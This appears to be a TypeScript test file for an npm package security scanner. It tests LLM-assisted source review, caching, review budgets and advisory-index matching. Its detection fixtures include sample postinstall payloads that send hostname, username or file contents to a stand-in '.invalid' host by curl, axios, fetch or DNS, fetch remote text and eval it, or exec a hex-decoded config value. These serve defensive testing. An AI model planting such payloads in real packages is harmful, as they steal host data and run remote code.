import assert from 'node:assert/strict';
import { afterEach, beforeEach, describe, it } from 'node:test';
import { createHash } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import Database from 'better-sqlite3';
import { NpmSafeEngine, SecurityLevel, Severity, FindingCategory, SourceReviewBudget, type NpmSafeEngineOptions } from '../src/index.js';
import { LlmConfigManager } from '../src/llm/llm-config.js';
import type { SourcePacket, SourceReview } from '../src/llm/source/types.js';
import type { AbbreviatedVersion, PackageMetadata } from '../src/registry/types.js';
import { makeTarball } from './helpers/package-tarball.js';
import { imageExample, importExample } from './helpers/embedded-fixture.js';
import { bodyExample, queryExample } from './helpers/browser-fixture.js';

const name = 'source-review-offline-fixture';
const modelBase = 'https://source-review-model.invalid/v1';
const tarballUrl = `https://registry.npmjs.org/${name}/fixture.tgz`;
// The wire fixtures include a full manifest and an intentionally missing distribution.
type FixtureVersion = Omit<AbbreviatedVersion, 'dist'> & { main?: string; dist?: AbbreviatedVersion['dist'] };
type RegistryFixture = Omit<PackageMetadata, 'versions'> & { versions: Record<string, FixtureVersion> };

/** Model replies below test integration semantics, not detection accuracy. */
describe('optional source review through the production engine', () => {
  let directory: string, originalFetch: typeof fetch, engine: NpmSafeEngine;
  let archive: Buffer, metadata: RegistryFixture;
  let registryCalls: number, downloads: number, metadataCalls: number, sourceCalls: number;
  let verdict: SourceReview['verdict'], modelFailure: boolean;
  let models: string[], packets: SourcePacket[];
  let duringModel: (() => void) | undefined;
  const options = (): NpmSafeEngineOptions => ({
    dbPath: path.join(directory, 'cache.db'), rulesConfigPath: path.join(directory, 'rules.json'),
    llmConfigPath: path.join(directory, 'llm.json'), rulesDir: path.join(directory, 'plugins'),
  });
  const configure = (sourceReview = true) => engine.setLlmConfig({
    enabled: true, sourceReview, apiKey: 'inert-fixture-key', baseUrl: modelBase, model: 'fixture-model-a',
  });

  beforeEach(() => {
    directory = mkdtempSync(path.join(os.tmpdir(), 'npm-safe-source-engine-'));
    originalFetch = globalThis.fetch;
    registryCalls = downloads = metadataCalls = sourceCalls = 0;
    verdict = 'benign'; modelFailure = false; models = []; packets = []; duringModel = undefined;
    archive = makeTarball([{path: 'package/index.js', content: 'export const answer = 42;\n'}]);
    metadata = {
      name, modified: '2026-01-01T00:00:00Z', readme: 'A harmless integration fixture.', 'dist-tags': {latest: '1.0.0'},
      versions: {'1.0.0': {name, version: '1.0.0', main: 'index.js',
        dist: {tarball: tarballUrl, integrity: 'sha512-' + createHash('sha512').update(archive).digest('base64')},
      }},
    };
    writeFileSync(path.join(directory, 'llm.json'), JSON.stringify({enabled: false}));
    globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
      const url = String(input);
      if (url === tarballUrl) { downloads++; return new Response(Uint8Array.from(archive)); }
      if (url === `https://registry.npmjs.org/${name}`) { registryCalls++; return new Response(JSON.stringify(metadata)); }
      assert.equal(url, `${modelBase}/chat/completions`, 'fixture must never reach an unexpected service');
      const request = JSON.parse(String(init?.body));
      const payload = JSON.parse(request.messages[1].content);
      models.push(request.model);
      if (!payload.packet) {
        metadataCalls++;
        return new Response(JSON.stringify({choices: [{message: {content: JSON.stringify({summary: 'Metadata fixture.', functionalMatch: true, suspiciousScore: 0, findings: []})}}]}));
      }
      sourceCalls++; packets.push(payload.packet);
      duringModel?.();
      if (modelFailure) return new Response('fixture failure', {status: 503});
      const first = (payload.packet as SourcePacket).files[0];
      const excerpt = first.excerpts[0];
      const response: SourceReview = {schemaVersion: 1, caseId: payload.caseId, verdict, confidence: 0.5,
        summary: 'Synthetic transport result; not a malware judgment.', limitations: ['Inert fixture only.'],
        findings: verdict === 'malicious' ? [{kind: 'integration-fixture', severity: 'critical',
          claim: 'Synthetic finding for aggregation tests.', reasoning: 'Tests plumbing, not semantic accuracy.',
          evidence: [{path: first.path, startOffset: excerpt.startOffset, endOffset: excerpt.endOffset, quote: excerpt.text}],
        }] : [],
      };
      return new Response(JSON.stringify({choices: [{message: {content: JSON.stringify(response)}}]}));
    }) as typeof fetch;
    engine = new NpmSafeEngine(options());
  });
  afterEach(() => {
    engine.close(); globalThis.fetch = originalFetch;
    rmSync(directory, {recursive: true, force: true});
  });

  it('uses local-first routing on fresh and cached metadata and sees a refreshed advisory index', async () => {
    engine.close();
    const index = path.join(directory, 'advisories.sqlite');
    engine = new NpmSafeEngine({ ...options(), malwareIndexPath: index });
    configure();
    const before = await engine.checkPackage(name, { localFirst: true });
    assert.equal(before.security.malwareAdvisories?.status, 'unavailable');
    assert.equal(before.security.sourceReview?.verdict, 'benign');
    assert.equal(sourceCalls, 1);
    engine.setLlmConfig({ enabled: false, sourceReview: false });
    assert.equal((await engine.checkPackage(name, { localFirst: true })).security.overallLevel, SecurityLevel.Unknown);
    const db = new Database(index);
    try {
      db.exec('PRAGMA application_id=0x4E534D49; PRAGMA user_version=1; CREATE TABLE metadata(key, value);' +
        'CREATE TABLE versions(name,version,id); CREATE TABLE ranges(name,id,events);');
      db.prepare('INSERT INTO metadata VALUES(?,?)').run('sha256', '1'.repeat(64));
      configure();
      const complete = await engine.checkPackage(name, { localFirst: true });
      assert.equal(complete.security.staticScan?.contentScan?.status, 'complete');
      assert.equal(complete.security.overallLevel, SecurityLevel.Safe);
      assert.equal(complete.security.malwareAdvisories?.status, 'no-match');
      assert.equal(complete.security.sourceReview, undefined);
      db.prepare('INSERT INTO versions VALUES(?,?,?)').run(name, '1.0.0', 'MAL-2026-123');
      metadata = { ...metadata, versions: { '1.0.0': { name, version: '1.0.0' } } };
      const matched = await engine.checkPackage(name, { forceRefresh: true, localFirst: true });
      assert.deepEqual(matched.security.malwareAdvisories?.advisories, ['MAL-2026-123']);
      assert.equal(matched.security.overallLevel, SecurityLevel.Dangerous);
      assert.equal(matched.security.sourceReview, undefined);
      assert.equal(sourceCalls, 1);
      assert.equal(metadataCalls, 0);
      db.exec('DELETE FROM versions;');
      const missingSource = await engine.checkPackage(name, { forceRefresh: true, localFirst: true });
      assert.equal(missingSource.security.overallLevel, SecurityLevel.Unknown);
      assert.equal(missingSource.security.sourceReview?.calls, 0);
    } finally { db.close(); }
  });

  for (const fixture of [
    { rule: 'content-startup-browser-cookie', level: SecurityLevel.Suspicious, field: 'query', source: queryExample },
    { rule: 'content-startup-browser-cookie', level: SecurityLevel.Suspicious, field: 'body', source: bodyExample },
    { rule: 'content-startup-browser-cookie', level: SecurityLevel.Suspicious, field: 'query', conditional: true, source: queryExample },
    { rule: 'content-startup-embedded-code', level: SecurityLevel.Suspicious, format: 'pe', source: imageExample },
    { rule: 'content-startup-embedded-code', level: SecurityLevel.Suspicious, format: 'javascript', source: importExample },
    { rule: 'content-startup-data-flow', level: SecurityLevel.Suspicious,
      source: 'import {exec} from "node:child_process"; exec(\'curl --data "$(hostname; pwd)" https://offline.invalid/record\')' },
    { rule: 'content-startup-data-flow', level: SecurityLevel.Suspicious, axios: true,
      source: 'import client from "axios";import os from "node:os";' +
        'const headers={sampleField:os.hostname(),tag:os.userInfo().username};' +
        'client.post("https://offline.invalid/record",{}, {headers});' },
    { rule: 'content-startup-data-flow', level: SecurityLevel.Suspicious, dns: true,
      source: 'import os from "node:os";import dns from "node:dns";' +
        'const value=os.hostname()+"."+os.userInfo().username+".offline.invalid";dns.resolve(value,()=>{})' },
    { rule: 'content-startup-code-flow', level: SecurityLevel.Dangerous,
      source: 'const text=await (await fetch("https://offline.invalid/record")).text(); if(text.trim()) eval(text)' },
    { rule: 'content-startup-file-transfer', level: SecurityLevel.Suspicious, file: true,
      source: 'import fs from "node:fs";import os from "node:os";' +
        'const text=fs.readFileSync("/opt/fixture/record.txt","utf8");' +
        'if(text) fetch("https://offline.invalid/record",{method:"POST",body:JSON.stringify({sampleField:text,tag:os.hostname()})});' },
    { rule: 'content-startup-decoded-config', level: SecurityLevel.Suspicious,
      source: 'import {readFileSync} from "node:fs"; import {exec} from "node:child_process";' +
        'const cfg=JSON.parse(readFileSync("settings.json","utf8")); exec(Buffer.from(cfg.sampleField,"hex").toString())' },
  ]) {
    const channel = fixture.conditional ? ' via a conditional import' : fixture.dns ? ' via DNS' : fixture.axios ? ' via Axios' :
      fixture.field || fixture.format ? ' via ' + (fixture.field ?? fixture.format) : '';
    it('routes ' + fixture.rule + channel + ' locally and preserves its evidence on a cache hit', async () => {
      const version = '1.0.0';
      const manifest = fixture.conditional ? { name, version, exports: { '.': { import: './check.mjs', default: './other.cjs' } } }
        : fixture.field ? { name, version, main: 'check.mjs' }
        : { name, version, scripts: { postinstall: 'node check.mjs' } };
      archive = makeTarball([{ path: 'package/package.json', content: JSON.stringify(manifest) },
        ...(fixture.conditional ? [{ path: 'package/other.cjs', content: 'void 0;' }] : []),
        { path: 'package/settings.json', content: JSON.stringify({ sampleField: Buffer.from('test data').toString('hex') }) },
        { path: 'package/check.mjs', content: fixture.source }]);
      const integrity = 'sha512-' + createHash('sha512').update(archive).digest('base64');
      metadata = { ...metadata, versions: { [version]: { ...manifest, dist: { tarball: tarballUrl, integrity } } } };
      const reviewBudget = new SourceReviewBudget({ maxCalls: 2 });
      const scan = async () => {
        const { security } = await engine.checkPackage(name, { localFirst: true, reviewBudget });
        assert.equal(security.overallLevel, fixture.level);
        assert.equal(security.reviewRoute, 'static-alert');
        const evidence = security.staticScan?.findings.find(f => f.ruleId === fixture.rule)?.startupFlow;
        assert.ok(evidence);
        if (fixture.format) {
          assert.equal(evidence.inputs[0].kind, 'encoded-literal');
          assert.equal(evidence.embedded?.format, fixture.format);
          assert.equal(evidence.decode?.encoding, 'base64');
          assert.doesNotMatch(JSON.stringify(evidence), /fixture|data:|TVqA|ZXhw/);
        }
        if (fixture.field) {
          assert.equal(evidence.inputs[0].kind, 'browser-cookie');
          assert.equal(evidence.browserCookie?.field, fixture.field);
          assert.doesNotMatch(JSON.stringify(evidence), /fixture|sampleField|collect|document/);
        } else if (fixture.axios) {
          assert.equal(evidence.sink.kind, 'http');
          assert.equal(evidence.destination, 'external');
          assert.deepEqual(evidence.inputs.map(input => input.kind), ['hostname', 'account']);
        } else assert.ok(evidence.guard || evidence.shell || evidence.decode || evidence.dns);
        if (fixture.dns) assert.deepEqual(evidence.dns, { client: 'node:dns', queries: 1 });
        if (fixture.file) {
          assert.equal(evidence.guard?.kind, 'nonempty-file');
          assert.equal(evidence.fileBody?.client, 'fetch');
          assert.equal(evidence.fileBody?.json?.line, 1);
        }
        assert.equal(evidence.phase, fixture.field ? 'module' : 'postinstall');
        assert.equal(evidence.moduleLoad, fixture.conditional ? 'import' : undefined);
        assert.doesNotMatch(JSON.stringify(evidence), /offline\.invalid|record|text\.trim|sampleField|settings\.json|test data/);
        assert.equal(security.sourceReview, undefined);
        return evidence;
      };
      const first = await scan();
      assert.deepEqual(await scan(), first);
      assert.equal(downloads, 1);
      // A source-review request obtains fresh bytes, even when static evidence
      // will ultimately stop the request from reaching a model.
      configure();
      assert.deepEqual(await scan(), first);
      assert.equal(registryCalls, 1);
      assert.equal(downloads, 2);
      assert.equal(reviewBudget.usedCalls, 0);
      assert.equal(sourceCalls + metadataCalls, 0);
    });
  }

  it('keeps a missing install entry unresolved through cache reuse and budgeted source review', async () => {
    engine.close();
    const index = path.join(directory, 'install-index.sqlite');
    const db = new Database(index);
    try {
      db.exec('PRAGMA application_id=0x4E534D49; PRAGMA user_version=1; CREATE TABLE metadata(key, value);' +
        'CREATE TABLE versions(name,version,id); CREATE TABLE ranges(name,id,events);');
      db.prepare('INSERT INTO metadata VALUES(?,?)').run('sha256', '1'.repeat(64));
    } finally { db.close(); }
    engine = new NpmSafeEngine({ ...options(), malwareIndexPath: index });
    const version = '1.0.0';
    const manifest = {name, version, scripts: {install: 'node missing.cjs'}};
    archive = makeTarball([{path: 'package/package.json', content: JSON.stringify(manifest)},
      {path: 'package/index.js', content: 'const answer = 42;'}]);
    metadata = {...metadata, versions: {[version]: {...manifest,
      dist: {tarball: tarballUrl, integrity: 'sha512-' + createHash('sha512').update(archive).digest('base64')}}}};
    const reviewBudget = new SourceReviewBudget({maxCalls: 1});
    await assert.rejects(engine.checkPackage(name, { reviewBudget }), /localFirst/);
    for (let i = 0; i < 2; i++) {
      const result = await engine.checkPackage(name, { localFirst: true, reviewBudget });
      assert.equal(result.security.reviewRoute, 'manual-review');
      assert.equal(result.security.overallLevel, SecurityLevel.Unknown);
      assert.equal(result.security.staticScan?.contentScan?.startupAnalysis?.reviews[0]?.reason, 'missing-entry');
    }
    assert.equal(downloads, 1);
    configure();
    assert.equal((await engine.checkPackage(name, {localFirst: true})).security.reviewRoute, 'manual-review');
    assert.equal(sourceCalls, 0);
    const batch = await engine.checkPackages([name, name, name], {localFirst: true, reviewBudget, concurrency: 3});
    assert.equal(sourceCalls, 1);
    assert.equal(metadataCalls, 0);
    assert.equal(reviewBudget.usedCalls, 1);
    assert.ok(batch.every(r => r.ok && r.result?.security.reviewRoute === 'bounded-review' &&
      r.result.security.overallLevel === SecurityLevel.Unknown));
    assert.equal(batch.filter(r => r.result?.security.sourceReview?.budgetExhausted).length, 2);
    assert.equal(batch.filter(r => r.result?.security.sourceReview?.verdict === 'benign').length, 1);
  });

  it('defaults off, including migration from a legacy enabled config without the source flag', async () => {
    assert.equal(engine.getLlmStatus().sourceReview, false);
    const result = await engine.checkPackage(name, {deep: true});
    assert.equal(result.security.sourceReview, undefined);
    assert.equal(result.security.overallLevel, SecurityLevel.Safe);
    assert.equal(sourceCalls + metadataCalls, 0);
    writeFileSync(path.join(directory, 'llm.json'), JSON.stringify({enabled: true, apiKey: 'inert-fixture-key'}));
    const legacy = new LlmConfigManager(path.join(directory, 'llm.json'));
    assert.equal(legacy.getConfig().sourceReview, false);
    assert.equal(legacy.getStatus().sourceReview, false);
  });

  it('keeps legacy metadata inference when source review is off and never uploads source without deep', async () => {
    configure(false);
    const first = await engine.checkPackage(name, {deep: true});
    assert.equal(first.security.llmScan?.enabled, true);
    assert.equal(first.security.sourceReview, undefined);
    assert.equal(metadataCalls, 1); assert.equal(sourceCalls, 0);
    engine.setLlmConfig({sourceReview: true});
    const second = await engine.checkPackage(name, {forceRefresh: true});
    assert.equal(second.security.sourceReview, undefined);
    assert.equal(metadataCalls, 2); assert.equal(sourceCalls, 0);
    assert.equal(downloads, 1, 'non-deep check must not acquire source');
  });

  it('shares one exact archive between static scanning and source inference without a metadata-model call', async () => {
    configure();
    const result = await engine.checkPackage(name, {deep: true});
    assert.equal(result.security.sourceReview?.status, 'complete');
    assert.equal(result.security.sourceReview?.verdict, 'benign');
    assert.equal(result.security.sourceReview?.archiveSha256, createHash('sha256').update(archive).digest('hex'));
    assert.equal(result.security.staticScan?.contentScan?.integrityVerified, true);
    assert.equal(result.security.llmScan, undefined);
    assert.equal(downloads, 1); assert.equal(sourceCalls, 1); assert.equal(metadataCalls, 0);
    assert.equal(packets[0].files[0].excerpts[0].text, 'export const answer = 42;\n');
  });

  it('never reuses a source verdict across checks, model changes, toggles or metadata-only requests', async () => {
    configure();
    await engine.checkPackage(name, {deep: true});
    engine.setLlmConfig({model: 'fixture-model-b'});
    verdict = 'unknown';
    const changed = await engine.checkPackage(name, {deep: true});
    assert.equal(changed.security.sourceReview?.verdict, 'unknown');
    assert.deepEqual(models, ['fixture-model-a', 'fixture-model-b']);
    assert.equal(registryCalls, 1); assert.equal(downloads, 2); assert.equal(sourceCalls, 2);
    const shallow = await engine.checkPackage(name);
    assert.equal(shallow.security.sourceReview, undefined);
    assert.equal(shallow.security.overallLevel, SecurityLevel.Safe);
    engine.setLlmConfig({sourceReview: false, enabled: false});
    const disabled = await engine.checkPackage(name, {deep: true});
    assert.equal(disabled.security.sourceReview, undefined);
    assert.equal(disabled.security.overallLevel, SecurityLevel.Safe);
    assert.equal(sourceCalls, 2);
  });

  for (const severity of [Severity.High, Severity.Critical]) for (const response of ['benign', 'unknown'] as const) {
    it(`retains a static ${severity} finding when the model returns ${response}`, async () => {
      configure(); verdict = response;
      engine.registerRule({id: 'source-aggregation-fixture', name: 'Fixture', description: '', enabled: true,
        severity, category: FindingCategory.Informational,
        match: () => [{ruleId: 'source-aggregation-fixture', ruleName: 'Fixture', severity,
          category: FindingCategory.Informational, message: 'Synthetic static rule finding.'}],
      });
      const result = await engine.checkPackage(name, {deep: true});
      assert.equal(result.security.overallLevel, severity === Severity.High ? SecurityLevel.Suspicious : SecurityLevel.Dangerous);
      assert.equal(result.security.overallScore, result.security.staticScan?.score);
      assert.equal(result.security.staticScan?.findings[0].severity, severity);
    });
  }

  it('adds model danger to the combined level while leaving static score and findings unchanged', async () => {
    configure(); verdict = 'malicious';
    const result = await engine.checkPackage(name, {deep: true});
    assert.equal(result.security.overallLevel, SecurityLevel.Dangerous);
    assert.equal(result.security.overallScore, 100);
    assert.equal(result.security.staticScan?.overallLevel, SecurityLevel.Safe);
    assert.equal(result.security.staticScan?.score, 100);
    assert.deepEqual(result.security.staticScan?.findings, []);
    assert.equal(result.security.sourceReview?.findings[0].filePath, 'package/index.js');
    assert.equal(result.security.sourceReview?.findings[0].lineNumber, 1);
  });

  for (const state of ['unknown', 'failure', 'unconfigured'] as const) {
    it(`does not report safe after a requested ${state} review`, async () => {
      if (state === 'unconfigured') engine.setLlmConfig({sourceReview: true, enabled: false});
      else configure();
      if (state === 'unknown') verdict = 'unknown';
      if (state === 'failure') modelFailure = true;
      const result = await engine.checkPackage(name, {deep: true});
      assert.equal(result.security.overallLevel, SecurityLevel.Unknown);
      assert.equal(result.security.staticScan?.overallLevel, SecurityLevel.Safe);
      assert.equal(result.security.sourceReview?.verdict, 'unknown');
      assert.equal(result.security.sourceReview?.status, state === 'unknown' ? 'complete' : state === 'failure' ? 'failed' : 'skipped');
      assert.equal(sourceCalls, state === 'unconfigured' ? 0 : 1);
    });
  }

  for (const state of ['integrity', 'download-policy'] as const) {
    it(`does not send source after ${state} failure`, async () => {
      configure();
      const dist = metadata.versions['1.0.0'].dist!;
      metadata = {...metadata, versions: {'1.0.0': {...metadata.versions['1.0.0'],
        dist: state === 'integrity' ? {...dist, integrity: 'sha512-AAAA'} : {...dist, tarball: 'https://untrusted.invalid/source.tgz'},
      }}};
      const result = await engine.checkPackage(name, {deep: true});
      assert.equal(result.security.sourceReview?.status, 'failed');
      assert.equal(result.security.sourceReview?.calls, 0);
      assert.notEqual(result.security.overallLevel, SecurityLevel.Safe);
      assert.equal(sourceCalls + metadataCalls, 0);
    });
  }

  it('propagates cancellation during a model call instead of converting it to an unknown clearance', async () => {
    configure();
    const controller = new AbortController();
    duringModel = () => controller.abort();
    await assert.rejects(engine.checkPackage(name, {deep: true, signal: controller.signal}), {name: 'AbortError'});
    assert.equal(sourceCalls, 1);
  });
});
